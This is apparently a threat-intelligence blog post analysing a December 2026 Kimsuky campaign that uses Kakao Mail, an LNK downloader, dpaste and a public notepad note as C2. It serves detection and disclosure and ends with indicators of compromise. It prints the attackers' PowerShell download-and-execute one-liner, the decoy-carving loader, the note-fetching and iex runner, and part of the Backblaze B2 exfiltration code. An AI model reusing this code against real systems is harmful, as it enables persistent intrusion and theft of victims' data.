---
title: "Kimsuky Runs C2 from a Public Notepad"
author: wh0arn1
pubDatetime: 2026-12-12T21:30:00+09:00
cover:
tags:
  - ThreatIntel
  - Kimsuky
draft: false
description: "Kimsuky sent a fake request for comments on a policy proposal through Kakao Mail and ran its command channel from one public notepad page, using a legitimate service at every stage."
---

## Overview

We found a Kakao Mail large-attachment link that delivers a ZIP archive with a malicious LNK file. In December 2026, Kimsuky sent a fake request for comments on a Q4 policy proposal report through Kakao Mail and used a public notepad page as its command channel. The attacker used legitimate services for every stage of the chain.

- **Delivery**: a Kakao Mail large-attachment link to a ZIP archive with an LNK file
- **Execution**: the LNK file pulls a PowerShell loader from `dpaste[.]com`, which opens a Hangul decoy
- **Persistence**: two scheduled tasks, `.ChromiAI` and `.ChromiUpdate`, that run every 41 minutes
- **C2**: one note on `hypernotepad[.]com`, whose hidden code the victim PC runs every 41 minutes
- **Observed payload**: a reconnaissance script that uploads a system profile to the attacker's Backblaze B2 bucket

## Infrastructure

The attacker used a different legitimate platform for each stage.

| Role | Service | Indicator |
|---|---|---|
| Delivery | Kakao Mail large attachment | uploader `brwb44@kakao[.]com` |
| Loader hosting | dpaste | `hxxps://dpaste[.]com/2XM666GQ7.txt` |
| Command and control | Hypernotepad | `hxxps://hypernotepad[.]com/n/7882aecadcb8edbb` |
| Icon and tool hosting | GitHub | `hxxps://github[.]com/correcttly` |
| Exfiltration | Backblaze B2 | key ID `0058fee3061a2160000000001` |

### GitHub account `correcttly`

`correcttly` is the GitHub account that hosts the LNK file's icon.

![GitHub profile of correcttly with the repositories spelling and dancer](img/kakao-notepad-github.png)

- **First repository**: `spelling`, created on 2025-11-13 at 07:37 UTC, first commit a minute later
- **Commit period**: until 2026-05-21
- **Commit author**: `correcttly <gdrf0029@daum[.]net>` on every commit
- **`spelling`**: four icon files, including this attack's LNK icon `h.ico`, and the earlier loader `spellcheck`
- **`dancer`**: a keylogger, `readme.ini`, and a remote-control kit, `am.bin`, both deleted after upload

| Repository | Commit time (UTC) | Change |
|---|---|---|
| `spelling` | 2025-11-13 07:38–09:16 | Added `w.ico`; added and revised `spellcheck` |
| `dancer` | 2025-12-29 08:08 | Added `readme.ini` |
| `spelling` | 2026-02-09 02:51 | Deleted `spellcheck` |
| `spelling` | 2026-02-10 08:38 | Added `h.ico`, the icon of the LNK file in this attack |
| `dancer` | 2026-02-10 09:07 | Deleted `readme.ini` |
| `spelling` | 2026-02-12, 2026-02-26 | Added `p.ico` and `d.ico` |
| `dancer` | 2026-05-21 01:03 | Added `am.bin` |
| `dancer` | 2026-05-21 01:07 | Deleted `am.bin` |

- **`readme.ini`**: a 64-bit AutoIt keylogger
  - Logs keystrokes and window titles to `%TEMP%\klogs.in`
  - Exits after 24 hours and has no network code
  - Records key codes, so Korean input appears as the Latin letters on the same keys
- **`am.bin`**: a ZIP archive for remote control on a hidden desktop
  - `1.exe` creates a hidden desktop and starts a signed Ammyy Admin 3.5 (`b.exe`) on it
  - `DLL.exe` saves the windows of a desktop named `sdfsed` as a JPEG image, `1.bmp`
  - The name of the desktop that `1.exe` creates is not in the file, so it is not confirmed to be `sdfsed`

Whether `readme.ini` and `am.bin` reached victims is unknown. The `hypernotepad[.]com` C2 note, last edited on 2026-12-02, holds only the reconnaissance script, with no code that downloads either file.

## Infection Chain

The chain moves through five steps:

1. The victim downloads the ZIP archive from the Kakao Mail link and opens the LNK file inside.
2. The LNK file runs hidden PowerShell that downloads and executes a loader from `dpaste[.]com`.
3. The loader opens the decoy carved from the LNK file and installs two scheduled tasks.
4. Every 41 minutes, one task saves the `hypernotepad[.]com` note and the other runs the code hidden in it.
5. The code in the note collects a system profile and uploads it to Backblaze B2.

### Delivery and LNK file

The ZIP archive was delivered through a Kakao Mail large-attachment link. The link redirects to Kakao Mail's attachment storage on Kakao's content delivery network, and the storage path names the account that uploaded the archive.

- **Archive**: `4분기 정책건의 보고서(안)에 대한 의견.zip` ("Comments on the Q4 policy proposal report (draft)")
- **Uploader**: `brwb44@kakao[.]com`
- **Contents**: one LNK file, 29,230 bytes, last modified on 2026-12-02
- **LNK target**: `C:\Windows\SysWOW64\cmd.exe`
- **LNK icon location**: `hxxps://raw.githubusercontent[.]com/correcttly/spelling/refs/heads/main/h.ico`

The icon at that location, `h.ico`, is a blue document icon in the style of the Hancom Office HWP file icon:

![h.ico, the blue document icon that the LNK file points to on GitHub](img/kakao-notepad-icon.png)

The LNK file runs a PowerShell command hidden with a simple character substitution. The same substitution key appears in an LNK file listed in a Genians Security Center report on a Kimsuky campaign, and in another LNK file on VirusTotal (see [Attribution](#attribution)).

Decoded, the command downloads a Base64 string from dpaste, decodes it and runs it:

```powershell
$sg=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String((New-Object -TypeName System.Net.WebClient).DownloadString('hxxps://dpaste[.]com/2XM666GQ7.txt')));iex $sg
```

The dpaste paste that holds the loader:

- **Title**: `1203DD`
- **Posted by**: dpaste user `AHN` (joined 2026-11-06)
- **Posted at**: about 06:56 UTC on 2026-12-02
- **Content**: 3.2 KB of plain text on a single line of Base64

![The dpaste page of paste 2XM666GQ7, titled 1203DD and posted by AHN, showing one line of Base64](img/kakao-notepad-dpaste.png)

### Decoy document

The decoy is an HWPX document appended to the LNK file from byte offset 5,709 onward. The document is a blank form titled `4분기 정책건의 보고서(안) 관련 의견` ("Comments regarding the Q4 policy proposal report (draft)").

![First page of the decoy, a blank form titled 4분기 정책건의 보고서(안) 관련 의견 (Comments regarding the Q4 policy proposal report (draft))](img/kakao-notepad-decoy.png)

- **Author and last editor**: `PEACE`
- **Created**: 2022-08-09
- **Saved with**: Hancom Office 13.0.0.564
- **Last edited**: 2026-12-01, one day before the LNK file's modification time in the archive

### Loader and persistence

The loader locates the LNK file by its size, 29,230 bytes, rather than by its name, and performs the following steps:

1. Search for a 29,230-byte file in the current folder, then up to two levels deep under `%TEMP%`.
2. Write bytes 5,709 to the end as a `.hwpx` file, open it for the victim, and delete the LNK file.
3. Drop `scandle.in`, `scandle.ps1`, `Flows.in` and `Flows.ps1` into `%APPDATA%`.
4. Register two scheduled tasks that repeat every 41 minutes.
5. Delete the PowerShell history file `ConsoleHost_history.txt`.

```powershell
$dfs=ls -Path '.\' | Where {$_.length -eq 29230};
if($dfs -eq $null) {$dfs=ls -Path $env:temp -depth 2 | Where {$_.length -eq 29230}};
if($dfs -ne $null ){$oP=$dfs.fullname.Replace('.lnk','.hwpx');
$file = [System.IO.File]::ReadAllBytes($dfs.fullname);$file1=[byte[]]$file[5709..29229];
[System.IO.File]::WriteAllBytes($op,$file1);&$op ;del $dfs.fullname -force}
```

The task names begin with a dot and contain the string `Chromi`. Each task runs a VBScript with a renamed `.in` extension, whose only job is to start the matching `.ps1` with `-ep bypass` and no window:

```text
wscript //b //e:vbscript %APPDATA%\scandle.in
wscript //b //e:vbscript %APPDATA%\Flows.in
```

| Scheduled task | First run | Runs | Purpose |
|---|---|---|---|
| `.ChromiAI` | 1 minute after registration | `scandle.in` → `scandle.ps1` | Note downloader |
| `.ChromiUpdate` | 4 minutes after registration | `Flows.in` → `Flows.ps1` | Extracts the code from the saved page and runs it |

### Note-based C2

Downloading and executing are split between the two tasks. `scandle.ps1` downloads the whole note page and stores it on disk:

```powershell
$g = "hxxps://hypernotepad[.]com/n/7882aecadcb8edbb"
$outputPath = "$env:appdata/FlowsUp"
If (-not (Test-Path $outputPath)) {
    New-Item -ItemType Directory -Path $outputPath | Out-Null
}
Invoke-WebRequest -Uri $g -OutFile "$outputPath\int.txt" -UseBasicParsing
```

`Flows.ps1` then extracts the code from the saved page and runs it:

1. Take the text between the strings `Sundun` and `DUEdn`.
2. Turn the HTML entity `&#x2B;`, which the notepad service writes for `+`, back into `+`.
3. Decode the Base64 and run it.

```powershell
$a="$env:appdata/FlowsUp/int.txt"
# [!code word:Sundun:2]
# [!code word:DUEdn]
$er=gc $a -raw;$b=[regex]::Match($er,'(?<=Sundun)(.*?)(?=DUEdn)').value; $b=$b.replace('&#x2B;','+'); $b=[System.Convert]::FromBase64String($b); $b=[System.Text.Encoding]::UTF8.GetString($b);
if($b.length -ne $null){iex $b}
```

The note used as C2 was created on the same day the LNK file was modified, five minutes before the dpaste paste was posted.

- **Title**: `1202Third`
- **Created**: 2026-12-02 06:51 UTC
- **Last edited**: 2026-12-02 06:52 UTC

The note holds Base64-encoded code.

![The hypernotepad note 1202Third holding Base64-encoded code](img/kakao-notepad-note.png)

In the note page's HTML, the Base64 code sits between the strings `Sundun` and `DUEdn`:

```text
# [!code word:Sundun:2]
# [!code word:DUEdn]
\u003Cp>SundunJEIyX0tFWV9JRCAgPSAiMDA1OGZlZTMwNjFhMjE2MDAwMDAwMDAwMSINCiRCMl9BUFBfS0VZID0g…XFBTUmVhZExpbmVcQ29uc29sZUhvc3RfaGlzdG9yeS50eHQiDQpkZWwgJGZnDUEdn\u003C\u002Fp>
```

### Reconnaissance script

Decoded, the note's code is a reconnaissance script. The script holds a Backblaze B2 key ID and application key in plain text, authenticates to B2 with them, and uploads what it collects.

```powershell
$B2_KEY_ID  = "0058fee3061a2160000000001"
$B2_APP_KEY = "[redacted]"
function C-B2 {
    $pair  = "$B2_KEY_ID"+":"+"$B2_APP_KEY"
    $basic = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($pair))
    $auth  = Invoke-RestMethod -Uri "hxxps://api.backblazeb2[.]com/b2api/v3/b2_authorize_account" -Headers @{ Authorization = "Basic $basic" }
```

The script saves what it collects to `%APPDATA%\Ahnlab\<yyyyMMddHHmmss>.txt`. The file is named after the collection time, and the folder after the Korean antivirus vendor AhnLab.

The file starts with the number of connected monitors and the collection time, followed by these headings:

| Heading in the file | What follows it |
|---|---|
| `vccc` | Installed antivirus products (SecurityCenter2) |
| `IP Address` | Output of `ipconfig /all` |
| `st` | OS name, version, install date, last boot time, architecture and language |
| `Prog` | Contents of `C:\Program Files (x86)` two levels deep, and of `C:\Program Files` |
| `PSDrive` | File system drives |
| `Recent` | Recently used files |

When collection is done, the script:

1. Uploads the file to the attacker's B2 bucket as `mn0200/<file name>`.
2. Waits nine seconds.
3. Deletes the file and the PowerShell command history.

### Earlier version of the loader

`spellcheck`, which sat in the `correcttly/spelling` repository from 2025-11-13 to 2026-02-09, is an earlier version of this loader. It works the same way as the current loader:

- It finds the LNK file by its size.
- It cuts the decoy out from byte offset 5,709.
- It registers two scheduled tasks. One saves a public note page, and the other runs the Base64 between two set strings in it.

The two versions differ in the LNK file size they search for, the decoy format, the note service used as C2 and the scheduled tasks:

| Item | 2025-11 `spellcheck` | 2026-12 `2XM666GQ7.txt` |
|---|---|---|
| LNK file size searched for | 9,892 bytes | 29,230 bytes |
| Decoy format | `.docx` | `.hwpx` |
| Note used as C2 | `hxxps://anotepad[.]com/notes/3gtngpn6` | `hxxps://hypernotepad[.]com/n/7882aecadcb8edbb` |
| Strings around the code | `struct` … `mmm` | `Sundun` … `DUEdn` |
| Folder for the saved page | `%APPDATA%\DropBoxTemp` | `%APPDATA%\FlowsUp` |
| VBScript and PowerShell file names | Random | `scandle`, `Flows` |
| Scheduled tasks | `Offices`, `OfficesUpdate`, every 50 minutes | `.ChromiAI`, `.ChromiUpdate`, every 41 minutes |

The earlier version also differs in these ways. It:

- Starts its second task five minutes after registration instead of four.
- Skips running the saved page's code when the page has not changed size.
- Writes `%APPDATA%\log.txt`.
- Leaves the PowerShell history in place.

## Attribution

We attribute this attack to **Kimsuky**. Compared with an attack that Genians Security Center attributes to Kimsuky, two LNK files from that report tie to this attack on different grounds:

- **Same LNK builder**: the LNK file listed in the report's indicators has the same substitution key, build metadata and icon URL as this attack's LNK file.
- **Same icon**: the LNK file the report analyzes in its body uses the same file as this attack's LNK icon.

### Same LNK builder

[Genians Security Center's report of 2026-11-16](https://www.genians.co.kr/en/blog/threat_intelligence/nodelinkrat) attributes this attack to Kimsuky with moderate confidence:

- **C2**: public note pages, June to October 2026
- **Spear-phishing emails**: 12–18 September 2026

Two LNK files on VirusTotal were made with the same builder as the LNK file in this attack. The first is listed by MD5 (`cbcb66b530fb4f03d7dc9d55271b2ce4`) in the Genians report's indicators.

| | This attack | Listed in the Genians report | Second LNK on VirusTotal |
|---|---|---|---|
| File name | `4분기 정책건의 보고서(안)에 대한 의견.lnk` | `개인정보 수집이용 동의서(양식).lnk` ("Consent to the collection and use of personal information (form)") | `통역의뢰.lnk` ("Interpretation request") |
| First submitted to VirusTotal | | 2026-10-02 | 2026-11-06 |
| Target | `C:\Windows\SysWOW64\cmd.exe` | Same | Same |
| Target created | 2019-03-19 04:45:17 UTC | Same | Same |
| Target accessed | 2024-12-12 03:57:03 UTC | Same | Same |
| Volume serial number | `b412-d645` | Same | Same |
| Substitution key | `45,39,58,63,60,61,46,42,116,36` | Same | Same |
| Icon location | `correcttly/spelling` `h.ico` on GitHub | Same | Same |
| Next stage from | `dpaste[.]com` | `notepal[.]me` | `notepal[.]me` |

The substitution key is part of each LNK file's command. The target times and volume serial number are recorded from the system where an LNK file is made, so matching values mean the files were made on the same system or from the same template file.

### Same icon

The LNK file that the Genians report analyzes points its icon at the GitHub repository `norrisk983/hukushima`. The report also notes that several GitHub repositories holding the same icon have been seen in similar attacks, so the icon is a lead for identifying the actor.

Both icon files in that repository are byte-for-byte copies of files in `correcttly/spelling`, the repository that serves the icon of this attack's LNK file:

| `norrisk983/hukushima` | `correcttly/spelling` | MD5 |
|---|---|---|
| `cs.ico` | `h.ico` (this attack's LNK icon) | `8b0122ebedc53f61ba8ff6940d1b5cad` |
| `www.ico` | `d.ico`, `w.ico` | `26c3aa5599218eb4b32c5a042f099320` |

![The GitHub repositories norrisk983/hukushima and correcttly/spelling side by side, with the identical cs.ico and h.ico marked](img/kakao-notepad-icon-repos.png)

Both icons were uploaded to `correcttly/spelling` first, and to `norrisk983/hukushima` months later.

| Icon | Uploaded to `correcttly/spelling` | Uploaded to `norrisk983/hukushima` | VirusTotal record |
|---|---|---|---|
| `h.ico` = `cs.ico` | 2026-02-10 | 2026-07-16 | Known only as `h.ico` and `cs.ico` |
| `w.ico` = `www.ico` | 2025-11-13 | 2026-07-20 | A widely shared Microsoft Word icon, on VirusTotal since 2020 |

### What changed from the case in the Genians report

Compared with the case in the Genians report, the lure, the way the LNK file is found, the scheduled tasks and the C2 setup have changed.

| Item | Genians report | This attack |
|---|---|---|
| Lure archive | `사례비 지급 신청_개인정보 동의서.zip` ("Honorarium payment application_Personal information consent") | `4분기 정책건의 보고서(안)에 대한 의견.zip` |
| LNK file | `사례비 지급 신청_개인정보 동의서.hwp.lnk` | `4분기 정책건의 보고서(안)에 대한 의견.lnk` |
| Delivery | Large-attachment feature of a Korean webmail service (not named in the report) | Large-attachment feature of Kakao Mail |
| LNK icon repository | `norrisk983/hukushima` on GitHub | `correcttly/spelling` on GitHub (holds the same `h.ico`) |
| How the LNK file is found | Size 51,200–56,200 bytes | Size 29,230 bytes |
| Where the decoy starts | After the string `Akcq39XFG5uEOZbN` | Byte offset 5,709 |
| Decoy | HWP | HWPX |
| Scheduled task | `CommonMaintenanceHost`, every 38 minutes | `.ChromiAI` and `.ChromiUpdate`, every 41 minutes |
| C2 note | `anotepad[.]com` | `hypernotepad[.]com` |
| C2 execution | One script, `UPA.ps1`, fetches the note and runs the Base64 between `887wgJs8` and `nfJgcBl` | One task saves the note, a second runs the Base64 between `Sundun` and `DUEdn` |

The note service used as C2 has changed, but the services used overlap with the case in the Genians report:

- The 2025-11 `spellcheck` loader used `anotepad[.]com` as C2, the same service as in the Genians report.
- The Genians report names `notepal[.]me` (used by `개인정보 수집이용 동의서(양식).lnk` and `통역의뢰.lnk`) and `hypernotepad[.]com` (used in this attack) among note services abused in similar cases.

## IoCs

### Network

| Type | Indicator | Description |
|---|---|---|
| URL | `hxxps://dpaste[.]com/2XM666GQ7.txt` | Loader |
| URL | `hxxps://hypernotepad[.]com/n/7882aecadcb8edbb` | C2 note |
| URL | `hxxps://anotepad[.]com/notes/3gtngpn6` | C2 note (2025-11 loader) |
| URL | `hxxps://raw.githubusercontent[.]com/correcttly/spelling/refs/heads/main/h.ico` | LNK icon |
| URL | `hxxps://github[.]com/correcttly/spelling` | Icon and loader hosting |
| URL | `hxxps://github[.]com/correcttly/dancer` | Tool hosting |
| Email | `brwb44@kakao[.]com` | ZIP uploader (Kakao Mail) |
| Email | `gdrf0029@daum[.]net` | GitHub commit author |
| Backblaze B2 key ID | `0058fee3061a2160000000001` | Exfiltration |

### Files

| File | MD5 | Description |
|---|---|---|
| `4분기 정책건의 보고서(안)에 대한 의견.zip` | `37757d8f41472d602be1088a5657fdd4` | Delivered archive |
| `4분기 정책건의 보고서(안)에 대한 의견.lnk` | `64b57d01f41b32d71bae395b5135886d` | LNK downloader |
| `4분기 정책건의 보고서(안)에 대한 의견.hwpx` | `7de7bba469871095a93ec8a8ce1d0066` | Decoy |
| `h.ico` | `8b0122ebedc53f61ba8ff6940d1b5cad` | LNK icon |
| `hxxps://dpaste[.]com/2XM666GQ7.txt` (decoded) | `c9c28147aa33fdc788359927ce2e81e2` | Loader |
| `scandle.in` | `9584c744d397e62a9707664242404337` | VBScript launcher |
| `scandle.ps1` | `a9edd7ce0a7f005a9d2a9c7c0c760572` | Note downloader |
| `Flows.in` | `40426c797e6c1f8d4cb71c8902616397` | VBScript launcher |
| `Flows.ps1` | `6840cc18b162402a69f5c86e6daa3bc5` | Note code runner |
| `hxxps://hypernotepad[.]com/n/7882aecadcb8edbb` (decoded) | `6dd7ed6d06104bec6270ed889c896bf8` | Reconnaissance |
| `readme.ini` | `180058d47f18f45d17d448a3f8422ae7` | AutoIt keylogger (uploaded to GitHub) |
| `readme.ini` (Base64 copy on VirusTotal) | `5552ecfdcec9a2728562e8de5fce5b54` | AutoIt keylogger, Base64-encoded |
| `am.bin` | `ad0779f09e76d5e537d51a1223fcf3ef` | Remote-control kit |
| `1.exe` | `fa506e7d980e17fe605511f3a2054ae9` | Hidden-desktop launcher |
| `b.exe` | `1c4f24910fb133f49ca2946d90c14d0b` | Ammyy Admin 3.5 |
| `DLL.exe` | `f14912b8f2eb8a630dc66c3e304dd207` | Screen capture |
| `settings3.bin` | `bf0f68e9fc8734f164be6e00397b2e70` | Data file in `am.bin` |

The MD5 values of `scandle.*` and `Flows.*` are of the content embedded in the loader. The loader writes it with `Set-Content`, which adds a line break at the end, so the files on disk hash differently.

### Host

| Type | Indicator | Description |
|---|---|---|
| Scheduled task | `.ChromiAI` | Persistence (note download) |
| Scheduled task | `.ChromiUpdate` | Persistence (note code run) |
| File | `%APPDATA%\scandle.in`, `%APPDATA%\scandle.ps1` | Note downloader |
| File | `%APPDATA%\Flows.in`, `%APPDATA%\Flows.ps1` | Note code runner |
| File | `%APPDATA%\FlowsUp\int.txt` | Saved C2 note |
| File | `%APPDATA%\Ahnlab\<yyyyMMddHHmmss>.txt` | Reconnaissance output |
| File | `%TEMP%\klogs.in` | Keylogger output |
| Strings around the code | `Sundun`, `DUEdn` | Location of the code in the C2 note |
| LNK substitution key | `45,39,58,63,60,61,46,42,116,36` | LNK command obfuscation |
